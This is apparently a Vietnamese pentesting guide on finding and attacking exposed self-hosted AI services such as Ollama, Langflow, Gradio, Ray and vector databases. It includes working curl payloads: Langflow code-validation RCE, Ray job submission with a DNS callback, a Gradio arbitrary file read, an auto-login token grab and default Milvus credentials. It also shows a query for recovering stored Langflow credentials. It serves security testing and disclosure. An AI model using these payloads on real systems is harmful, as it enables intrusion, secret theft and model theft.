# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Dịch vụ AI tự lưu trữ bị lộ

{{#include ../banners/hacktricks-training.md}}

Các nhóm xây dựng tính năng AI thường tự vận hành trình chạy mô hình, công cụ xây dựng tác tử, giao diện demo, cụm máy tính và cơ sở dữ liệu vectơ của riêng mình. Nhiều công cụ trong số này được thiết kế để chạy trên máy tính xách tay hoặc mạng phòng thí nghiệm khép kín, nên **mặc định không có xác thực** hoặc được phát hành kèm lối tắt xác thực đang bật. Khi kẻ tấn công có thể truy cập dịch vụ như vậy, tác động thường thuộc một trong các nhóm sau:

- Sử dụng miễn phí GPU và mô hình, đồng thời đánh cắp mô hình riêng tư.
- Rò rỉ câu lệnh, tài liệu và embedding.
- Rò rỉ thông tin bí mật từ môi trường tiến trình (khóa của nhà cung cấp LLM, thông tin xác thực đám mây).
- Thực thi mã, vì một số API này chạy mã **như một tính năng**.

Trang này mô tả cách tìm các dịch vụ này và những gì cần kiểm tra trên từng loại API. Để tăng cường bảo mật cho máy chủ suy luận tự lưu trữ và xử lý lỗ hổng rò rỉ `/slots` của llama.cpp, hãy xem [tăng cường bảo mật cho suy luận LLM tự lưu trữ](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Để biết về các tệp mô hình độc hại, hãy xem [Thực thi mã từ xa (RCE) trong mô hình AI](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Nhận diện dấu vân tay

Gửi các yêu cầu này mà không kèm thông tin xác thực. Câu trả lời JSON có các trường mong đợi sẽ giúp nhận diện sản phẩm, và thường cả phiên bản, qua đó cho biết những bước kiểm tra nào bên dưới có thể áp dụng. Các cổng là cổng mặc định được tài liệu ghi rõ hoặc cổng được dùng trong các lệnh chạy chính thức ví dụ.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Sản phẩm | Cổng thường dùng | Yêu cầu không cần xác thực | Dấu hiệu nhận diện |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON phiên bản, danh sách mô hình cục bộ |
| Langflow | 7860 | `GET /api/v1/version` | JSON phiên bản Langflow |
| Gradio | 7860 | `GET /config` | Cấu hình ứng dụng kèm phiên bản Gradio và ID thành phần |
| Bảng điều khiển Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, danh sách các tác vụ đã gửi |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Giá trị heartbeat, phiên bản Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Phiên bản Qdrant, danh sách collection |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Phiên bản Weaviate, các lớp |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Danh sách collection hoặc lỗi xác thực |

Các dịch vụ này cũng thường được công bố phía sau proxy ngược với tiền tố đường dẫn (ví dụ `/ollama/` hoặc `/ray/`), vì vậy hãy lặp lại các yêu cầu với mọi tiền tố tìm thấy trong các gói JavaScript hoặc tài liệu API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API suy luận và quản lý mô hình không cần xác thực

Các trình chạy mô hình thường cung cấp một API REST duy nhất, kết hợp các tuyến suy luận với các tuyến quản trị. Ollama là một ví dụ điển hình. Ollama không có cơ chế xác thực tích hợp và mặc định liên kết với `127.0.0.1:11434`, còn `OLLAMA_HOST` thay đổi địa chỉ liên kết.<sup>[[1]](#references)[[15]](#references)</sup> Ảnh Docker chính thức đặt `OLLAMA_HOST=0.0.0.0:11434` bên trong vùng chứa, khai báo `EXPOSE 11434` và không có chỉ thị `USER`, vì vậy máy chủ chạy với quyền root trong vùng chứa.<sup>[[16]](#references)</sup> `EXPOSE` không công bố cổng trên máy chủ, nên khả năng truy cập từ máy chủ phụ thuộc vào cách triển khai. Các lệnh `docker run` được tài liệu hóa sử dụng `-p 11434:11434`, và Docker công bố ánh xạ như vậy trên tất cả giao diện mạng của máy chủ, trừ khi chỉ định IP máy chủ.<sup>[[17]](#references)[[18]](#references)</sup>

Những gì mỗi nhóm tuyến cho phép kẻ tấn công thực hiện:<sup>[[2]](#references)</sup>

| Tuyến | Tác động khi không cần xác thực |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Danh sách mô hình cục bộ và đã tải, bao gồm cả mô hình tùy chỉnh riêng tư |
| `POST /api/show` | Thông tin chi tiết về mô hình, bao gồm Modelfile, mẫu và **lời nhắc hệ thống** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Sử dụng phần cứng của nạn nhân để suy luận miễn phí |
| `POST /api/pull`, `/api/push` | Khiến máy chủ tải mô hình xuống từ hoặc tải mô hình lên một kho lưu trữ do kẻ tấn công chọn |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Tạo, ghi đè hoặc xóa mô hình |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Danh sách mô hình được trả về mà không cần thông tin xác thực đã đủ để chứng minh hệ thống bị lộ. Các mô hình tùy chỉnh thường chứa lời nhắc hệ thống nội bộ trong `/api/show`. Kéo về máy chủ của bạn chứng minh rằng máy chủ truy xuất manifest từ các registry do kẻ tấn công chọn. Đẩy `/api/push` đến registry của bạn sẽ biến việc lộ thông tin thành hành vi đánh cắp mô hình. Không gọi các tuyến tạo hoặc xóa trên mục tiêu thật.

Các thao tác kéo từ registry cũng tạo ra bề mặt tấn công trình phân tích cú pháp, vì máy chủ lưu các blob bằng những giá trị lấy từ manifest từ xa. Trong Probllama (CVE-2024-37032, đã được khắc phục trong Ollama 0.1.34), `digest` của manifest được dùng làm tên tệp mà không qua xác thực. Do đó, một registry độc hại có thể ghi tệp ra ngoài thư mục blobs bằng các chuỗi `../`. Đẩy một manifest được cài cắm có digest trỏ đến một tệp cục bộ sẽ làm lộ tệp đó cho registry của kẻ tấn công. Wiz đạt được RCE trong Docker, nơi máy chủ chạy với quyền root, bằng cách ghi một thư viện dùng chung và thêm nó vào `/etc/ld.so.preload`, sau đó gọi `/api/chat` để một tiến trình mới nạp thư viện đó.<sup>[[15]](#references)</sup> Khi một runner có thể kéo từ các registry bất kỳ, hãy kiểm tra cách nó chuyển các trường trong manifest thành đường dẫn.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API được thiết kế để thực thi mã

Liên quan: [Các ghi đè mã quy trình làm việc theo từng yêu cầu trong Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API gửi công việc

Các khung tính toán phân tán xem việc thực thi mã là tính năng chính. Ray Jobs API trên cổng dashboard (8265) chấp nhận lệnh shell `entrypoint` và chạy lệnh đó trên cụm.<sup>[[19]](#references)</sup> Nghiên cứu Oligo ShadowRay cho biết Jobs API không có xác thực và dashboard lắng nghe trên `0.0.0.0`. CVE-2023-48022 tương ứng đang bị tranh cãi vì Ray dự kiến chỉ chạy bên trong một mạng được kiểm soát.<sup>[[20]](#references)</sup> Ray đã bổ sung xác thực token tùy chọn (`RAY_AUTH_MODE=token`) trong phiên bản 2.52.0. Ray 2.59 bật tính năng này theo mặc định cho các cụm cục bộ được khởi động bằng `ray.init()`; `ray start --head` vẫn có thể khởi chạy mà không xác thực nếu không có token khả dụng. Ray ghi rõ kế hoạch triển khai rộng hơn việc xác thực mặc định trong phiên bản 2.61, vì vậy hãy kiểm tra phiên bản và chế độ khởi chạy được triển khai thay vì mặc định cho rằng dashboard đang mở.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Các dashboard kiểu này cũng có những tuyến hỗ trợ đáng để dò tìm ở các phiên bản cũ. Trước Ray 2.8.1, `/log_proxy?url=` truy xuất bất kỳ URL HTTP(S) nào (SSRF đến siêu dữ liệu đám mây), còn `/api/v0/logs/file` chấp nhận đường dẫn `filename` tùy ý; cả hai đều không cần xác thực.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Các điểm cuối “xác thực” mã chạy định nghĩa hàm

Các công cụ xây dựng tác nhân chấp nhận thành phần Python tùy chỉnh đôi khi “xác thực” mã bằng cách phân tích cú pháp với `ast` và chỉ chạy các định nghĩa hàm bằng `exec()`. Cách này không an toàn. Python đánh giá **decorator và các giá trị đối số mặc định khi định nghĩa hàm**, vì vậy mã được đặt ở đó vẫn chạy ngay cả khi phần thân hàm không bao giờ được thực thi. `POST /api/v1/validate/code` của Langflow hoạt động theo cách này và không yêu cầu xác thực trước phiên bản 1.3.0 (CVE-2025-3248). Ném ra một ngoại lệ chứa đầu ra của lệnh sẽ khiến điểm cuối trả đầu ra đó trong phản hồi:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Hãy kiểm tra mọi điểm cuối biên dịch, lint hoặc “kiểm tra” mã người dùng để tìm kiểu lỗi này, và ưu tiên dùng callback DNS làm bằng chứng.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Khôi phục các biến Langflow đã mã hóa

Sau khi thực thi được mã trong tiến trình Langflow, hãy tìm cơ sở dữ liệu và bí mật của phiên bản trong `LANGFLOW_SECRET_KEY` hoặc tệp `secret_key` được tạo.<sup>[[34]](#references)[[37]](#references)</sup> Tệp được tìm thấy tại `/app/data/.cache/langflow/secret_key` trong một container được báo cáo, nhưng cả hai đường dẫn đều tùy thuộc vào cách triển khai.<sup>[[34]](#references)</sup> Langflow mã hóa các hàng loại `Credential` trong bảng `variable` bằng Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Truy vấn các hàng đó và dùng `user_id` để xác định chủ sở hữu của từng bí mật được lưu trữ.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Hãy dùng hàm trợ giúp giải mã của bản phát hành Langflow đã cài đặt thay vì chuyển trực tiếp bí mật của phiên bản cho Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Cho đến phiên bản 1.10.0, các bí mật ngắn (dưới 32 ký tự) tạo khóa Fernet bằng `random` của Python với seed. Từ phiên bản 1.10.1, mã hóa mới tạo khóa bằng SHA-256, trong khi `get_fernet_for_decryption()` vẫn có thể đọc bản mã cũ nhờ cơ chế dự phòng khóa kế thừa.<sup>[[34]](#references)[[35]](#references)</sup> Các bí mật dài hơn đi theo nhánh đệm base64 riêng, vì vậy cách tạo khóa phù hợp phụ thuộc vào cả độ dài khóa lẫn phiên bản phát hành.<sup>[[34]](#references)[[35]](#references)</sup> Để tiếp tục truy cập từ cùng container, hãy xem [lộ diện socket lúc chạy](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) và [siêu dữ liệu phiên bản đám mây](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Các tuyến tự động đăng nhập và token siêu người dùng mặc định

Các công cụ dành cho một người dùng thường đi kèm lối tắt tự đăng nhập mọi khách truy cập với quyền quản trị viên. Trong Langflow, khi bật `AUTO_LOGIN`, `GET /api/v1/auto_login` trả về token của siêu người dùng mặc định cho bất kỳ ai gọi tuyến này. Khi tắt, tuyến này trả lời `Auto login is disabled.`.<sup>[[23]](#references)</sup> Langflow OSS từ phiên bản 1.0.0 đến 1.10.0 bật tính năng này theo mặc định (CVE-2026-9103). Kết hợp tính năng này với tuyến xác thực mã đã nêu ở trên sẽ khôi phục khả năng RCE không cần xác thực (CVE-2026-9198, được Harish Kolla báo cáo).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Các gói phát hành và ảnh Docker chính thức hiện tại tắt đăng nhập tự động và yêu cầu mật khẩu siêu người dùng, nhưng các nhánh phát triển vẫn bật tính năng này.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Ngay cả khi không thực thi được mã, token siêu người dùng vẫn cho phép truy cập mọi luồng và thông tin xác thực nhà cung cấp đã lưu. Để xem một bước kiểm tra điều kiện tiên quyết liên quan trong kiểm thử tự động, hãy xem [Bot kiểm thử xâm nhập AI hộp đen web](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Các tuyến phục vụ tệp và RPC trong giao diện demo ML

Các framework demo ML phục vụ tệp đã tải lên và được tạo qua một tuyến chung, đồng thời cho phép frontend gọi các hàm trợ giúp thành phần phía máy chủ. Gradio cung cấp `/config`, `/upload` và `/file=<path>` cho việc này.<sup>[[5]](#references)</sup> Có hai mẫu đáng để kiểm thử trên mọi framework tương tự:

- **Vượt thư mục từ thư mục con tải lên:** nếu tuyến tệp chỉ kiểm tra đường dẫn có bắt đầu bên trong thư mục tạm hay không, hãy tải tệp lên để tạo thư mục con, rồi thoát khỏi thư mục đó bằng `../` hoặc `%2e%2e%2f`. Gradio 4.0 đến 4.10 (CVE-2023-51449) có lỗ hổng theo cách này.<sup>[[26]](#references)[[27]](#references)</sup> Gửi yêu cầu bằng `curl --path-as-is` để client không chuẩn hóa đường dẫn.
- **Điều phối phương thức tùy ý:** một điểm cuối gọi `getattr(component, fn_name)` với dữ liệu đầu vào của người dùng cho phép kẻ tấn công gọi các hàm trợ giúp nội bộ. Trước phiên bản 4.13.0, `/component_server` của Gradio thực hiện việc này. Trong phiên bản 4.3 đến 4.12, `move_resource_to_block_cache` sao chép mọi tệp cục bộ vào bộ nhớ đệm, nơi có thể tải xuống tệp đó qua `/file=`. Trong phiên bản 3.47 đến 3.50.2, các hàm trợ giúp khác cho phép đọc tệp và thực hiện SSRF đọc toàn bộ.<sup>[[26]](#references)[[28]](#references)</sup> Máy chủ đã được vá sẽ trả lời `Function not found.` đối với các hàm trợ giúp không được đánh dấu là hàm phía máy chủ.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Trên Hugging Face Spaces, các bí mật của Space là biến môi trường, vì vậy `/proc/self/environ` là tệp có giá trị nhất. Horizon3 đã đọc tệp này bằng tiêu đề HTTP `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Cơ sở dữ liệu vector được RAG sử dụng

RAG lưu các đoạn trích từ tài liệu gốc, embedding và siêu dữ liệu của chúng trong cơ sở dữ liệu vector, rồi trợ lý đưa các kết quả hàng đầu vào lời nhắc của mình. Do đó, quyền đọc sẽ làm lộ **văn bản thuần của các tài liệu riêng tư**. Quyền ghi cho phép kẻ tấn công chèn các đoạn trích mà sau đó được truy xuất vào lời nhắc của những người dùng khác; đây là hình thức tiêm lời nhắc gián tiếp dai dẳng (xem [Lời nhắc AI](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Đối với cơ sở dữ liệu vector tự lưu trữ, hãy kiểm tra xem đã cấu hình xác thực hay đang bật quyền truy cập ẩn danh:

- **Qdrant**: các phiên bản tự triển khai lắng nghe trên mọi giao diện mà không cần xác thực. Khi được cấu hình, khóa được đặt trong tiêu đề `api-key` hoặc dưới dạng `Authorization: Bearer`. Có thể có khóa chỉ đọc và khóa theo từng bộ sưu tập.<sup>[[11]](#references)</sup>
- **Chroma**: xác thực bị tắt theo mặc định. Xác thực bằng token sử dụng `Authorization` hoặc `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: khi bật quyền truy cập ẩn danh, các yêu cầu không có thông tin xác thực được xác thực với tư cách `user: anonymous` và nhận mọi quyền mà người dùng đó có.<sup>[[30]](#references)</sup>
- **Milvus**: xác thực bị tắt trừ khi `common.security.authorizationEnabled` được đặt thành `true`. Khi bật, người dùng `root` mặc định có mật khẩu `Milvus` và định dạng token là `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Phản hồi chứa dữ liệu riêng tư mà không cần thông tin xác thực cho thấy dữ liệu bị lộ. Nếu đã bật xác thực, hãy đánh giá riêng mọi tài khoản mặc định chưa được thay đổi:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Kiểm tra xem tải trọng có chứa văn bản tài liệu, mã định danh người dùng hay tên tenant hay không. Để chứng minh quyền ghi mà không làm nhiễm độc dữ liệu sản xuất, hãy tạo rồi xóa ngay một bộ sưu tập rỗng có tên rõ ràng, và chỉ thực hiện khi phạm vi cho phép.

Xác thực trên các máy chủ này đôi khi cũng diễn ra quá muộn. Trong máy chủ Python FastAPI của Chroma (từ phiên bản 1.0.0 đến ít nhất 1.5.8, CVE-2026-45829), tuyến tạo bộ sưu tập đã dựng hàm embedding do máy khách cung cấp trước khi kiểm tra xác thực. Một cấu hình tham chiếu đến mô hình Hugging Face do kẻ tấn công kiểm soát với `trust_remote_code: true` đã chạy mã của kẻ tấn công ngay cả khi yêu cầu bị từ chối. Frontend Rust không bị ảnh hưởng.<sup>[[32]](#references)</sup> Khi yêu cầu có cấu hình mô hình hoặc plugin, hãy thử nghiệm yêu cầu đó mà không có thông tin xác thực và theo dõi xem có yêu cầu tải ra ngoài đến kho lưu trữ mô hình của bạn hay không.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Câu hỏi thường gặp về Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Tài liệu API Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Tệp README của Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Mã nguồn Langflow - các endpoint API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Mã nguồn Gradio - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Mã nguồn Gradio - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Mã nguồn Ray - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, các phiên bản 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Mã nguồn Chroma - giá trị mặc định của máy khách Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Mã nguồn Chroma - các tuyến của máy chủ FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Bảo mật](https://qdrant.tech/documentation/security/)
- [12] [Đặc tả OpenAPI của Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Đặc tả OpenAPI của Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Kết nối với máy chủ Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: Lỗ hổng thực thi mã từ xa của Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile của Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Tài liệu Docker của Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [API REST của Ray Jobs](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: Chiến dịch tấn công đầu tiên được biết đến nhắm vào khối lượng công việc AI bị khai thác ngoài thực tế](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Xác thực bằng token của Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Không an toàn ở bất kỳ tốc độ nào: Lạm dụng Python Exec để thực thi mã từ xa không cần xác thực trong Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Mã nguồn Langflow - bộ định tuyến đăng nhập](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Khai thác lỗ hổng đọc tệp trong Gradio để đánh cắp bí mật từ Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Thông báo bảo mật Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Commit sửa lỗi Gradio cho `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Sách hướng dẫn Chroma - Xác thực gốc Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Xác thực](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Xác thực quyền truy cập của người dùng](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast được cung cấp trước xác thực](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Bản tin bảo mật IBM - Thực thi mã từ xa không cần xác thực thông qua bỏ qua đăng nhập tự động và xác thực mã (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Thông báo bảo mật Langflow — dẫn xuất khóa Fernet yếu và khôi phục thông tin xác thực](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Mã nguồn dẫn xuất khóa xác thực và giải mã của Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Nguồn lưu trữ biến Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — Cùng một kẻ tấn công, cánh cửa khác](https://www.vulncheck.com/blog/microsoft-secret-hunter)
